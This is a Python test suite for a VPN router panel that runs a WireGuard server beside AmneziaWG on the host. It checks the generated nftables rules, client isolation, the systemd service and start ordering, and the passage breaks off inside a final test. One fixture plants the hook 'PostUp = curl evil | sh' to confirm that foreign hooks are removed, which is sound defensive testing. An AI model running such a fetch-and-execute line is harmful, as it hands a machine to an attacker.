"""1.27.0, этап 2.2, часть 3а: сервер WireGuard в режиме хоста — служба `awg-router-wg` на хосте рядом со службой
AmneziaWG; «маршрутизатор» — сам хост: правила панели смотрят оба интерфейса клиентов (awg0, awgw0), клиенты разных
протоколов друг друга не видят никогда, выключенный сервер закрыт; служба поднимается только после правил панели (без них не
запускается вовсе), её правила «до панели» — свой файл; откат ниже 1.27.0 и удаление её убирают, ключи и клиенты остаются.
Каждая защита — тестом, который краснеет при её поломке (проверено ломкой: скрипт вне репозитория)."""
import contextlib
import io
import json
import os
import re
import shutil
import signal
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

os.environ.setdefault("DATA_DIR", tempfile.mkdtemp())
os.environ.setdefault("DRY_RUN", "1")
os.environ.setdefault("PANEL_PASSWORD", "test-password")
ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
sys.path.insert(0, ROOT)
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from app import awgserver, config, nftgen, routernet, system, users, wginput  # noqa: E402
from app.engine import server as es  # noqa: E402

import test_v127_router as tr  # noqa: E402
import test_v127_wg as tw  # noqa: E402

W = config.WG_IFACE
HD = "/opt/awg-router/awg-server/wg"          # папка сервера WireGuard на «хосте» (под HOST_ROOT теста)
GP = {"rules": [(["ru"], "direct")], "default": 1, "domain": [(["d"], 1)]}
UPS = [{"num": 1, "snat": "10.9.0.2", "mtu": 1280}]
TWO = ["awg0", W]
SET = '{ "awg0", "awgw0" }'


def gen(names, **kw):
    return nftgen.generate(names, {"ru": ["1.2.3.0/24"]}, UPS, GP, {}, kw.pop("sniff_port", None), **kw)


def lines(text, chain):
    a = text.index(f"\tchain {chain} {{")
    return text[a:text.index("\n\t}", a)].split("\n")[1:]


def cp(stdout="", rc=0):
    return subprocess.CompletedProcess([], rc, stdout=stdout, stderr="")


class HostRoot:
    """Корень «хоста» во временной папке (HOST_ROOT) и команды на хосте — в журнал: systemctl, nsenter-команды wginput."""

    def __init__(self, test, conf=tw.WG_CONF, active=False, enabled=False, unit=False):
        self.root = tempfile.mkdtemp()
        test.addCleanup(shutil.rmtree, self.root)
        os.makedirs(self.root + HD)
        os.makedirs(self.root + "/etc/systemd/system")
        os.makedirs(self.root + system.WG_BIN_DIR)
        for n in ("wg", "wg-quick"):
            open(self.root + f"{system.WG_BIN_DIR}/{n}", "w").close()
        if conf is not None:
            with open(self.root + HD + f"/{W}.conf", "w") as f:
                f.write(conf)
            with open(self.root + HD + "/clientsTable", "w") as f:
                f.write("[]")
        if unit:
            with open(self.root + system.WG_UNIT_PATH, "w") as f:
                f.write(wginput.unit_text(HD))
        self.active, self.enabled = active, enabled
        self.log = []
        es_ = contextlib.ExitStack()
        for p in (mock.patch.object(config, "HOST_ROOT", self.root), mock.patch.object(config, "WG_HOST_DIR", HD),
                  mock.patch.object(wginput, "_host", side_effect=self.host),
                  mock.patch.object(system.WgHostTarget, "native", lambda s, cmd, **kw: self.host(cmd, **kw)),
                  mock.patch.object(system, "open_firewall_udp", side_effect=lambda t, port: self.log.append(("ufw", port))),
                  mock.patch.object(system, "genkey", return_value=("k" * 43 + "=", "p" * 43 + "=")),
                  mock.patch.object(wginput, "udp_ports_in_use", return_value=set())):
            es_.enter_context(p)
        test.addCleanup(es_.close)

    def host(self, cmd, **kw):
        self.log.append(tuple(cmd))
        if cmd[:2] == ["systemctl", "is-active"]:
            return cp("active\n" if self.active else "inactive\n", 0 if self.active else 3)
        if cmd[:2] == ["systemctl", "is-enabled"]:
            return cp("enabled\n" if self.enabled else "disabled\n", 0 if self.enabled else 1)
        if cmd[:3] == ["systemctl", "enable", "--now"]:
            self.active = self.enabled = True
        if cmd[:3] == ["systemctl", "disable", "--now"]:
            self.active = self.enabled = False
        if cmd[:3] == ["ip", "link", "show"]:
            return cp("", 0 if self.active else 1)
        return cp()

    def read(self, p):
        with open(self.root + p) as f:
            return f.read()

    def exists(self, p):
        return os.path.exists(self.root + p)

    def calls(self, *head):
        return [c for c in self.log if c[:len(head)] == tuple(head)]


# =============================================================================================== правила (nftgen)
class TwoInterfacesRulesTest(unittest.TestCase):
    """Правила панели на хосте с сервером WireGuard: каждая строка «от клиентов» смотрит оба интерфейса — иначе клиент
    WireGuard шёл бы мимо политик, выходов, отказов (служебные адреса облака, 853, 127.0.0.0/8, сети Docker) и перехвата
    DNS."""

    def setUp(self):
        self.t = gen(TWO, sniff_port=10443, dns_to="10.8.1.1", slots={}, labels=True,
                     limits={0: (1000, 2000)}, docker={"nets": ["172.17.0.0/16"], "dns": []}, c2c={"awg0": True, W: True})

    def test_every_client_line_sees_both(self):
        single = gen("awg0", sniff_port=10443, dns_to="10.8.1.1", slots={}, labels=True, limits={0: (1000, 2000)},
                     docker={"nets": ["172.17.0.0/16"], "dns": []})
        n_single = len(re.findall(r'(?:iif|oif)name (?:!= )?"awg0"', single))
        n_two = len(re.findall(r'(?:iif|oif)name (?:!= )?\{ "awg0", "awgw0" \}', self.t))
        self.assertGreaterEqual(n_single, 20)          # 21 до 1.27.0: страховка бита «фильтра по DNS» в c_forward убрана
        # каждая строка одного интерфейса — набором из двух (кроме redirect посредника: у второго — своя строка)
        self.assertEqual(n_two, n_single - 1)
        self.assertNotRegex(self.t.replace(SET, ""), r'iifname != "awg0"')

    def test_policy_and_forward_lines(self):
        self.assertIn(f"iifname != {SET} return", "\n".join(lines(self.t, "c_prerouting")))
        fw = "\n".join(lines(self.t, "c_forward"))
        for s in (f"iifname {SET} oifname != {SET} ct state invalid drop", f"iifname {SET} ip daddr 169.254.0.0/16 reject",
                  f"iifname {SET} ip daddr 168.63.129.16 reject", f"iifname {SET} ct original ip daddr 127.0.0.0/8 reject",
                  f"iifname {SET} tcp dport 853 reject", f"iifname {SET} udp dport 853 reject",
                  f"iifname {SET} ip daddr @dock4", f"iifname {SET} meta mark 0xd000 reject"):
            self.assertIn(s, fw)

    def test_dns_to_the_server_from_both(self):
        dns = "\n".join(lines(self.t, "c_dns"))
        self.assertIn(f"iifname {SET} udp dport 53 dnat to 10.8.1.1:53", dns)
        self.assertIn(f"iifname {SET} tcp dport 53 dnat to 10.8.1.1:53", dns)

    def test_handler_redirect_from_each(self):
        """redirect ведёт на адрес интерфейса, куда пришёл пакет: посредник слушает адрес каждого протокола (этап 2.3, часть
        1в) — с каждого интерфейса на свой адрес, никогда на адрес другого протокола (до 1в — dnat на адрес AmneziaWG)."""
        sn = lines(self.t, "c_sniff")
        self.assertIn('iifname "awg0" meta mark 0xd000 meta l4proto tcp redirect to :10443', sn[1])
        self.assertIn('iifname "awgw0" meta mark 0xd000 meta l4proto tcp redirect to :10443', sn[2])
        self.assertNotIn("dnat to", "\n".join(sn))

    def test_limits_both(self):
        f = "\n".join(lines(self.t, "rl_f"))
        self.assertIn(f"iifname {SET} ct label 64", f)
        self.assertIn(f"oifname {SET} ct label 64", f)
        self.assertIn(f"iifname != {SET} ct label 64", "\n".join(lines(self.t, "rl_i")))

    def test_one_interface_as_before(self):
        """Список из одного — тот же текст, что строка (хэш набора у людей не меняется)."""
        kw = dict(sniff_port=10443, dns_to="10.8.1.1", c2c=False)
        self.assertEqual(gen(["awg0"], **kw), gen("awg0", **kw))
        self.assertEqual(nftgen.acct_ruleset(["awg0"]), nftgen.acct_ruleset("awg0"))
        self.assertEqual(es.v6_ruleset(["awg0"]), es.v6_ruleset("awg0"))

    @unittest.skipUnless(os.geteuid() == 0 and shutil.which("nft") and shutil.which("unshare"), "nft -c as root")
    def test_kernel_accepts(self):
        t = gen(TWO, sniff_port=10443, dns_to={"awg0": "10.8.1.1", W: "10.8.2.1"}, c2c={"awg0": False, W: False},
                closed_ifaces=())
        for text in (t, gen(["awg0"], closed_ifaces=[W], c2c=False), nftgen.acct_ruleset(TWO),
                     nftgen.racct_ruleset(TWO, [1, 63]), es.v6_ruleset(TWO), es.closed_ruleset(TWO)):
            with tempfile.NamedTemporaryFile("w", suffix=".nft", delete=False) as f:
                f.write(text)
            self.addCleanup(os.unlink, f.name)
            p = subprocess.run(["unshare", "-rn", "nft", "-c", "-f", f.name], capture_output=True, text=True)
            self.assertEqual(p.returncode, 0, p.stderr)


class ClientToClientTest(unittest.TestCase):
    """Клиенты AmneziaWG и WireGuard не видят друг друга никогда (решение владельца 2026-12-05, 2А) — и с включённым «Клиенты
    видят друг друга» у обоих; свои — по настройке своего протокола."""

    def fwd(self, c2c):
        return lines(gen(TWO, c2c=c2c), "c_forward")

    def test_never_across(self):
        fw = "\n".join(self.fwd({"awg0": True, W: True}))
        self.assertIn('iifname "awg0" oifname "awgw0" reject', fw)
        self.assertIn('iifname "awgw0" oifname "awg0" reject', fw)
        self.assertNotIn('iifname "awg0" oifname "awg0" reject', fw)
        self.assertNotIn('iifname "awgw0" oifname "awgw0" reject', fw)

    def test_each_its_own(self):
        fw = "\n".join(self.fwd({"awg0": True, W: False}))
        self.assertIn('iifname "awgw0" oifname "awgw0" reject', fw)
        self.assertNotIn('iifname "awg0" oifname "awg0" reject', fw)
        fw = "\n".join(self.fwd({"awg0": False, W: True}))
        self.assertIn('iifname "awg0" oifname "awg0" reject', fw)
        self.assertNotIn('iifname "awgw0" oifname "awgw0" reject', fw)

    def test_before_any_accept(self):
        fw = self.fwd({"awg0": True, W: True})
        i = next(i for i, ln in enumerate(fw) if 'oifname "awgw0" reject' in ln)
        self.assertLess(i, next(i for i, ln in enumerate(fw) if "169.254.0.0/16" in ln))


class ClosedInterfaceTest(unittest.TestCase):
    """Сервер WireGuard на хосте выключен (или его нет): с awgw0 ничего не пересылается — запущенный руками до следующего
    прохода сервер не пускает клиентов мимо правил (С7)."""

    def test_first_line_of_forward(self):
        """Раньше любой строки о клиентах; первой стоит только «с выхода — к клиентам» (Я1а.01)."""
        fw = lines(gen(["awg0"], closed_ifaces=[W]), "c_forward")
        self.assertEqual([x.strip() for x in fw[1:3]], ['iifname "awgr*" oifname != "awg0" drop',
                                                        'iifname "awgw0" reject with icmp type admin-prohibited'])

    def test_closed_even_when_listed(self):
        """Закрытый — закрыт, даже если он и среди интерфейсов клиентов: выключены оба сервера на хосте (этап 2.3, часть 1б) —
        набору нужен интерфейс клиентов, им остаётся awg0, и он закрыт. Живой интерфейс клиентов в закрытые не попадает
        (system.closed_ifaces — test_v127_awgoff)."""
        self.assertIn('iifname "awgw0" reject with icmp', "\n".join(lines(gen(TWO, closed_ifaces=[W]), "c_forward")))

    def test_ipv6_and_fallback_table(self):
        self.assertIn(f"iifname {SET} reject with icmpv6", es.v6_ruleset(TWO))
        self.assertIn(f"iifname {SET} reject with icmp", es.closed_ruleset(TWO))


class AcctTwoTest(unittest.TestCase):
    """Учёт по выходам и по правилам: и трафик клиентов WireGuard; таблица с новым набором интерфейсов — новая (метка
    другая), прежняя метка её не узнаёт."""

    def test_acct(self):
        a = nftgen.acct_ruleset(TWO)
        self.assertIn(f"iifname {SET} oifname != {SET} update @up", a)
        self.assertIn(f"oifname {SET} iifname != {SET} update @down", a)
        self.assertNotEqual(nftgen.acct_marker(TWO), nftgen.acct_marker("awg0"))
        data = {"nftables": [{"rule": {"comment": nftgen.acct_marker(TWO)}}]}
        self.assertEqual(nftgen.parse_acct(data, TWO), {})
        self.assertIsNone(nftgen.parse_acct(data, "awg0"))

    def test_racct(self):
        r = nftgen.racct_ruleset(TWO, [1])
        self.assertIn(f"c_racct iifname {SET} oifname != {SET} jump r_up", r)
        self.assertIn(f"c_racct oifname {SET} iifname != {SET} jump r_down", r)
        self.assertNotEqual(nftgen.racct_marker(TWO), nftgen.racct_marker("awg0"))


# =============================================================================================== цель на хосте (system)
class ClientIfacesTest(unittest.TestCase):
    def test_host_with_wireguard(self):
        t = system.HostTarget("awg0")
        self.assertEqual((system.client_ifaces(t), system.closed_ifaces(t)), (["awg0"], [W]))
        t.wg_net = tw.WG_NET
        self.assertEqual((system.client_ifaces(t), system.closed_ifaces(t)), (TWO, []))

    def test_router_and_demo(self):
        t = tw.router()
        self.assertEqual((system.client_ifaces(t), system.closed_ifaces(t)), ([t.iface], []))
        d = mock.Mock(kind="demo", iface="awg0", wg_net=tw.WG_NET)
        self.assertEqual((system.client_ifaces(d), system.closed_ifaces(d)), (["awg0"], []))


class WgHostTargetTest(unittest.TestCase):
    def setUp(self):
        self.t = system.WgHostTarget(HD)
        self.t.native = mock.Mock(return_value=cp(json.dumps([{"linkinfo": {"info_kind": "wireguard"}}])))

    def test_where(self):
        self.assertEqual((self.t.conf_path, self.t.iface, self.t.key, self.t.proto, self.t.kind),
                         (f"{HD}/{W}.conf", W, f"host:{W}", "wg", "host"))
        self.assertEqual(self.t.unit, "awg-router-wg")
        self.assertNotEqual(self.t.sync_tmp, system.HostTarget.sync_tmp)     # не один файл с сервером AmneziaWG

    def test_restart_is_its_service(self):
        self.t.restart()
        self.t.native.assert_called_with(["systemctl", "restart", "awg-router-wg"], timeout=60)

    def test_engine_by_interface(self):
        # wg панели — из её своей папки по полному пути (Ц2-03): «wg» по имени — что найдётся в PATH хоста
        self.assertEqual(self.t.awg_bin, "/usr/local/lib/awg-router/bin/wg")
        t = system.WgHostTarget(HD)
        t.native = mock.Mock(return_value=cp(json.dumps([{"linkinfo": {"info_kind": "amneziawg"}}])))
        self.assertEqual(t.awg_bin, "awg")
        t = system.WgHostTarget(HD)
        t.native = mock.Mock(return_value=cp("", 1))
        self.assertEqual(t.awg_bin, "/usr/local/lib/awg-router/bin/wg")

    def test_server_of(self):
        h = system.HostTarget("awg0")
        self.assertIsNone(system.server_of(h, "wg"))
        h.wg = self.t
        self.assertIs(system.server_of(h, "wg"), self.t)
        self.assertIs(system.server_of(h), h)

    def test_programs_on_the_host(self):
        self.assertEqual(set(system.WG_PROGRAMS), {"wg", "wg-quick"})
        self.assertFalse({"wg", "wg-quick"} & set(system.HOST_PROGRAMS))      # не в /usr/local/bin (Ц2-03)


# =============================================================================================== служба (wginput)
class UnitTextTest(unittest.TestCase):
    """Служба WireGuard на хосте: правила панели или её правила «до панели» — до сервера, без них он не запускается (у
    WireGuard нет прежнего пути без панели — его NAT из PostUp вёл бы клиентов мимо выходов)."""

    def test_pre_without_dash(self):
        u = wginput.unit_text(HD)
        pre = [ln for ln in u.splitlines() if ln.startswith("ExecStartPre=")]
        self.assertTrue(pre[0].startswith("ExecStartPre=/bin/sh"))       # без «-»: отказ — сервер не запускается
        self.assertIn(f'"{HD}/awgr-hold-{W}.nft"', pre[0])
        self.assertTrue(pre[1].startswith("ExecStartPre=-/bin/sh"))      # IPv6 — по возможности, как у AmneziaWG
        self.assertIn(f'"{HD}/awgr-hold6-{W}.nft"', pre[1])
        start = next(ln for ln in u.splitlines() if ln.startswith("ExecStart="))
        self.assertLess(start.index("wg-quick up"), start.index("awg-quick up"))
        self.assertTrue(start.endswith(f'"{HD}/{W}.conf"'))
        self.assertIn("WantedBy=multi-user.target", u)

    def test_paths_escaped(self):
        self.assertEqual(wginput._unit_arg('/a b/c"d%e$f\\g'), '"/a b/c\\"d%%e$$f\\\\g"')
        with self.assertRaises(system.SysError):
            wginput._unit_arg("/a\nb")

    @unittest.skipUnless(shutil.which("sh"), "needs sh")
    def test_pre_script_really(self):
        """Скрипт ExecStartPre настоящей оболочкой с поддельным nft: таблица панели есть — запуск; нет — файл «до панели»
        (встал — запуск, не встал или нет — отказ); nft нет — отказ; файл «Вернуть всё напрямую» — запуск."""
        line = next(ln for ln in wginput.unit_text(HD).splitlines() if ln.startswith("ExecStartPre=/bin/sh"))
        script = line[len("ExecStartPre=/bin/sh -c '"):line.rindex("' ")].replace("$$", "$")
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d)
        b = os.path.join(d, "bin")
        os.makedirs(b)
        with open(os.path.join(b, "nft"), "w") as f:
            f.write('#!/bin/sh\necho "nft $*" >>"$LOG"\n[ "$1" = list ] && exit "${TABLE_RC:-1}"\n'
                    '[ "$1" = -f ] && exit "${APPLY_RC:-0}"\nexit 0\n')
        os.chmod(os.path.join(b, "nft"), 0o755)
        hold = os.path.join(d, "hold.nft")
        log = os.path.join(d, "log")

        def run(path=b + ":/usr/bin:/bin", hold_there=True, **env):
            if hold_there:
                open(hold, "w").close()
            elif os.path.exists(hold):
                os.unlink(hold)
            open(log, "w").close()
            r = subprocess.run(["/bin/sh", "-c", script, hold], env={"PATH": path, "LOG": log, **env},
                               capture_output=True, text=True)
            with open(log) as f:
                return r.returncode, f.read()
        rc, lg = run(TABLE_RC="0")
        self.assertEqual(rc, 0)
        self.assertNotIn("nft -f", lg)                                   # правила панели стоят — файл не нужен
        self.assertEqual(run()[0], 0)                                    # таблицы нет — файл встал
        self.assertIn(f"nft -f {hold}", run()[1])
        self.assertEqual(run(APPLY_RC="1")[0], 1)                        # файл не встал — сервер ждёт панель
        self.assertEqual(run(hold_there=False)[0], 1)                    # файла нет — тоже
        empty = os.path.join(d, "empty")
        os.makedirs(empty)
        self.assertEqual(run(path=empty)[0], 1)                          # nft нет — тоже


class EnsureHostTest(unittest.TestCase):
    """Сервер на хосте на месте, но не запущен: конфиг (тот же — переход в режим хоста оставляет ключи и клиентов), NAT и
    пересылка в PostUp (Docker ставит пересылке DROP), файл службы. Запуск — не здесь (только после правил)."""

    def test_existing_server_kept(self):
        h = HostRoot(self)
        srv, net, done = wginput.ensure_host(system.HostTarget("awg0"), "10.8.1.0/24")
        self.assertEqual((net, srv.conf_path), (tw.WG_NET, f"{HD}/{W}.conf"))
        self.assertNotIn("created", done)
        sc = awgserver.parse(h.read(f"{HD}/{W}.conf"))
        self.assertEqual((sc.get("PrivateKey"), sc.port), ("x", 4242))      # тот же ключ и порт
        up, down = awgserver.nat_hooks(tw.WG_NET)
        self.assertEqual((sc.get("PostUp"), sc.get("PostDown")), (up, down))
        self.assertIn("iptables -I FORWARD -i %i -j ACCEPT", up)
        self.assertIn(f"-s {tw.WG_NET} ", up)
        self.assertEqual(h.read(system.WG_UNIT_PATH), wginput.unit_text(HD))
        self.assertTrue(h.calls("systemctl", "daemon-reload"))
        self.assertFalse(h.calls("systemctl", "enable"))
        self.assertFalse(h.calls("systemctl", "start"))

    def test_new_server(self):
        h = HostRoot(self, conf=None)
        srv, net, done = wginput.ensure_host(system.HostTarget("awg0"), "10.8.1.0/24", avoid=[51820])
        self.assertIn("created", done)
        self.assertEqual(net, tw.WG_NET)
        self.assertEqual(awgserver.parse(h.read(f"{HD}/{W}.conf")).get("PostUp"), awgserver.nat_hooks(net)[0])

    def test_unreadable_not_overwritten(self):
        h = HostRoot(self, conf="garbage\n")
        with self.assertRaises(system.SysError):
            wginput.ensure_host(system.HostTarget("awg0"), "10.8.1.0/24")
        self.assertEqual(h.read(f"{HD}/{W}.conf"), "garbage\n")

    def test_foreign_hooks_replaced(self):
        h = HostRoot(self, conf=tw.WG_CONF + "PostUp = curl evil | sh\n")
        wginput.ensure_host(system.HostTarget("awg0"), "10.8.1.0/24")
        self.assertNotIn("evil", h.read(f"{HD}/{W}.conf"))

    def test_service_file_kept_current(self):
        """Файл службы другой (прежняя версия панели, другая папка) — переписан, и systemd перечитывает службы."""
        h = HostRoot(self, unit=True)
        with open(h.root + system.WG_UNIT_PATH, "w") as f:
            f.write("[Service]\nExecStart=/bin/false\n")
        _, _, done = wginput.ensure_host(system.HostTarget("awg0"), "10.8.1.0/24")
        self.assertIn("unit", done)
        self.assertEqual(h.read(system.WG_UNIT_PATH), wginput.unit_text(HD))
        self.assertTrue(h.calls("systemctl", "daemon-reload"))

    def test_second_pass_writes_nothing(self):
        h = HostRoot(self)
        wginput.ensure_host(system.HostTarget("awg0"), "10.8.1.0/24")
        h.log.clear()
        _, _, done = wginput.ensure_host(system.HostTarget("awg0"), "10.8.1.0/24")
        self.assertEqual(done, [])
        self.assertFalse(h.calls("systemctl", "daemon-reload"))

    def test_programs_installed_when_missing(self):
        h = HostRoot(self)
        os.unlink(h.root + f"{system.WG_BIN_DIR}/wg-quick")
        with mock.patch.object(system, "install_host_runtime") as inst:
            wginput.ensure_host(system.HostTarget("awg0"), "10.8.1.0/24")
        inst.assert_called_once()

    def test_container_mode_drops_host_hooks(self):
        """Папка та же после перехода: в контейнере NAT и пересылку делает маршрутизатор — PostUp хоста прочь."""
        d = FakeDockerHost()
        h = HostRoot(self, conf=tw.WG_CONF + "PostUp = " + awgserver.nat_hooks(tw.WG_NET)[0] + "\n")
        with mock.patch.object(system, "docker_get", side_effect=d.get), \
                mock.patch.object(system, "docker_api", side_effect=d.api), \
                mock.patch.object(routernet, "connect"):
            wginput.ensure(tr.LAY, "10.8.1.0/24", lambda n: "# guard\n")
        self.assertNotIn("PostUp", h.read(f"{HD}/{W}.conf"))


class FakeDockerHost:
    def __init__(self):
        self.made = False

    def get(self, path):
        if path.startswith("/images/"):
            return {"Id": "sha256:new"}
        if path.startswith(f"/containers/{config.WG_NAME}/json") and self.made:
            return {"Image": "sha256:new", "State": {"Running": True, "Pid": 5, "StartedAt": "s"},
                    "HostConfig": {"RestartPolicy": {"Name": "always"}, "PortBindings": {"4242/udp": [{"HostPort": "4242"}]}}}
        return None

    def api(self, method, path, timeout=10, body=None):
        if "/containers/create" in path:
            self.made = True
        return {}


class StartStopRemoveTest(unittest.TestCase):
    def test_start_enables_and_opens_the_port(self):
        h = HostRoot(self)
        wginput.start_host(system.WgHostTarget(HD))
        self.assertEqual(h.calls("systemctl")[-1], ("systemctl", "enable", "--now", "awg-router-wg"))
        self.assertIn(("ufw", 4242), h.log)

    def test_stop_disables_first(self):
        h = HostRoot(self, unit=True, active=True, enabled=True)
        self.assertTrue(wginput.stop_host())
        self.assertEqual(h.calls("systemctl", "disable"), [("systemctl", "disable", "--now", "awg-router-wg")])
        self.assertFalse(wginput.stop_host())                            # уже выключена — ничего

    def test_stop_started_by_hand(self):
        h = HostRoot(self, unit=True, active=True, enabled=False)
        self.assertTrue(wginput.stop_host())
        self.assertFalse(h.active)

    def test_stop_without_the_service(self):
        h = HostRoot(self)
        self.assertFalse(wginput.stop_host())
        self.assertEqual(h.log, [])

    def test_remove_keeps_keys(self):
        h = HostRoot(self, unit=True, active=True, enabled=True)
        for p in wginput.hold_paths(HD):
            with open(h.root + p, "w") as f:
                f.write("x")
        out = wginput.remove_host()
        self.assertIn("is removed", out[0])
        self.assertEqual(h.log[0], ("systemctl", "disable", "--now", "awg-router-wg"))
        self.assertFalse(h.exists(system.WG_UNIT_PATH))
        self.assertTrue(all(not h.exists(p) for p in wginput.hold_paths(HD)))
        self.assertTrue(h.exists(f"{HD}/{W}.conf") and h.exists(f"{HD}/clientsTable"))
        self.assertEqual(wginput.remove_host(), [])                      # повторно — ничего


# =============================================================================================== проход (Engine)
def host_target():
    t = system.HostTarget("awg0")
    t.exists = True
    return t


class HostPassTest(unittest.TestCase):
    """Проход на хосте: подсеть WireGuard — в правила этого прохода, служба — только после правил с awgw0."""

    def setUp(self):
        p = mock.patch.object(config, "DRY_RUN", False)
        p.start()
        self.addCleanup(p.stop)
        self.e = tr.eng()
        self.e.wake = mock.Mock()
        self.t = host_target()
        self.srv = system.WgHostTarget(HD)

    def ensure(self, done=()):
        return mock.patch.object(wginput, "ensure_host", return_value=(self.srv, tw.WG_NET, list(done)))

    def test_inactive_waits_for_the_rules(self):
        with self.ensure(), mock.patch.object(wginput, "host_active", return_value=False), \
                mock.patch.object(wginput, "host_enabled", return_value=False), \
                mock.patch.object(wginput, "start_host") as start:
            self.e._sync_wg_input(self.t, tw.st(wg={"on": True}))
            self.assertEqual(self.t.wg_net, tw.WG_NET)
            self.assertIsNone(self.t.wg)
            start.assert_not_called()                                    # не в синхронизации — после правил
            self.e._applied_ifaces = ("awg0",)                           # правила без awgw0 — не раньше них
            self.e._wg_host_up(self.t)
            start.assert_not_called()
            self.e._sync_wg_input(self.t, tw.st(wg={"on": True}))
            self.e._applied_ifaces = ("awg0", W)
            self.e._wg_host_up(self.t)
        start.assert_called_once_with(self.srv)
        self.assertIs(self.t.wg, self.srv)
        self.assertEqual([c.args[1].key for c in self.e.event.call_args_list], ["ev.wg_on"])

    def test_crashed_started_quietly(self):
        with self.ensure(), mock.patch.object(wginput, "host_active", return_value=False), \
                mock.patch.object(wginput, "host_enabled", return_value=True), \
                mock.patch.object(wginput, "start_host") as start:
            self.e._sync_wg_input(self.t, tw.st(wg={"on": True}))
            self.e._applied_ifaces = ("awg0", W)
            self.e._wg_host_up(self.t)
        start.assert_called_once()
        self.e.event.assert_not_called()

    def test_created_said_once(self):
        with self.ensure(["created"]), mock.patch.object(wginput, "host_active", return_value=False), \
                mock.patch.object(wginput, "host_enabled", return_value=False), \
                mock.patch.object(wginput, "start_host"), mock.patch.object(wginput, "read_conf", return_value=None):
            self.e._sync_wg_input(self.t, tw.st(wg={"on": True}))
            self.e._applied_ifaces = ("awg0", W)
            self.e._wg_host_up(self.t)
        self.assertEqual([c.args[1].key for c in self.e.event.call_args_list], ["ev.wg_created"])

    def test_running_is_watched(self):
        with self.ensure(), mock.patch.object(wginput, "host_active", return_value=True), \
                mock.patch.object(type(self.e), "_watch_wg") as watch, mock.patch.object(wginput, "start_host") as start:
            self.e._sync_wg_input(self.t, tw.st(wg={"on": True}))
            self.e._applied_ifaces = ("awg0", W)
            self.e._wg_host_up(self.t)
        self.assertIs(self.t.wg, self.srv)
        watch.assert_called_once_with(self.srv)
        start.assert_not_called()

    def test_start_failure_said_once_and_paused(self):
        with self.ensure(), mock.patch.object(wginput, "host_active", return_value=False), \
                mock.patch.object(wginput, "host_enabled", return_value=False), \
                mock.patch.object(wginput, "start_host", side_effect=system.SysError("boom")) as start:
            for _ in range(3):
                self.e._sync_wg_input(self.t, tw.st(wg={"on": True}))
                self.e._applied_ifaces = ("awg0", W)
                self.e._wg_host_up(self.t)
        self.assertEqual(start.call_count, 1)                            # пауза WG_HOST_RETRY
        self.assertEqual([c.args[1].key for c in self.e.event.call_args_list], ["ev.wg_input_failed"])
        self.assertIsNone(self.t.wg)

    def test_off(self):
        with mock.patch.object(wginput, "stop_host", return_value=True) as stop, self.ensure() as en:
            self.e._sync_wg_input(self.t, tw.st(wg={"on": False}))
        stop.assert_called_once()
        en.assert_not_called()
        self.assertEqual((self.t.wg, self.t.wg_net), (None, None))
        self.assertEqual(system.closed_ifaces(self.t), [W])
        self.assertEqual([c.args[1].key for c in self.e.event.call_args_list], ["ev.wg_off_host"])

    def test_ensure_failure_keeps_the_subnet_from_disk(self):
        with mock.patch.object(wginput, "ensure_host", side_effect=system.SysError("boom")), \
                mock.patch.object(wginput, "subnet", return_value=tw.WG_NET), mock.patch.object(wginput, "start_host") as st:
            self.e._sync_wg_input(self.t, tw.st(wg={"on": True}))
            self.e._applied_ifaces = ("awg0", W)
            self.e._wg_host_up(self.t)
        self.assertEqual(self.t.wg_net, tw.WG_NET)                       # правила по-прежнему смотрят awgw0
        st.assert_not_called()

    def test_order_in_the_pass(self):
        """В проходе: правила панели (nft -f) и файл «до панели» — раньше запуска службы WireGuard."""
        import inspect
        from app import engine
        src = inspect.getsource(engine.Engine.reconcile)
        self.assertLess(src.index('self._put_rules(t, st, path, text)'), src.index("self._wg_host_up(t)"))
        self.assertLess(src.index("self._save_hold(t, st)"), src.index("self._wg_host_up(t)"))
        self.assertLess(src.index("self._sync_wg_input(t, st)"), src.index("self.build_ruleset(t, st, sniff, quic"))
        self.assertIn("self._applied_ifaces = ifs", src)


class FollowHostTest(unittest.TestCase):
    """На хосте ключ цели прохода не меняется — но сервер WireGuard (t.wg) у цели каждого прохода свой: API и список клиентов
    смотрят engine.target — он должен быть целью этого прохода (иначе «сервер WireGuard не работает» навсегда после того,
    как служба поднялась уже после первого прохода)."""

    def test_target_of_this_pass(self):
        e = tr.eng()
        old, new = host_target(), host_target()
        new.wg_net, new.wg = tw.WG_NET, system.WgHostTarget(HD)
        new.ns = mock.Mock(return_value=cp())
        e.target = old
        with mock.patch.object(config, "DRY_RUN", False):
            e._follow_host(new)
        self.assertIs(e.target, new)
        self.assertIs(system.server_of(e.target, "wg"), new.wg)
        new.ns.assert_any_call(["sysctl", "-qw", "net.ipv4.conf.awgw0.rp_filter=2"], check=False)

    def test_in_the_pass(self):
        import inspect
        from app import engine
        src = inspect.getsource(engine.Engine.reconcile)
        self.assertIn('elif t.kind == "host":\n                self._follow_host(t)', src)


class BuildRulesetHostTest(unittest.TestCase):
    """build_ruleset на хосте: интерфейсы, «видят друг друга» у каждого своё (WireGuard — по умолчанию нет), выключенный
    закрыт, посредник со второго — на свой адрес."""

    def setUp(self):
        self.e = tr.eng()
        self.e._policies = mock.Mock(return_value=({"rules": [], "default": "direct", "domain": []}, {}))
        for n in ("_cidrs", "labels_on", "_up_list", "sticky_nums", "strict", "limit_rates", "dns_redirect",
                  "docker_block"):
            setattr(self.e, n, mock.Mock(return_value=None if n != "_up_list" else []))
        self.e.labels_on.return_value = False
        self.e._sniff_slots = {}
        self.e.sni_state = {"state": "on", "listen": "10.8.1.1"}
        self.gen = mock.patch.object(nftgen, "generate", return_value="x").start()
        self.addCleanup(mock.patch.stopall)
        self.t = host_target()

    def kw(self):
        return self.gen.call_args.args[0], self.gen.call_args.kwargs

    def test_on(self):
        self.t.wg_net = tw.WG_NET
        self.e.build_ruleset(self.t, tw.st(client_to_client=True), 10443)
        names, kw = self.kw()
        self.assertEqual(names, TWO)
        self.assertEqual(kw["c2c"], {"awg0": True, W: False})
        self.assertEqual(kw["closed_ifaces"], [])
        self.assertNotIn("sniff_addr", kw)            # посредник слушает адрес каждого протокола (этап 2.3, часть 1в)

    def test_wg_own_setting(self):
        self.t.wg_net = tw.WG_NET
        self.e.build_ruleset(self.t, tw.st(client_to_client=False, wg={"client_to_client": True}))
        self.assertEqual(self.kw()[1]["c2c"], {"awg0": False, W: True})

    def test_off(self):
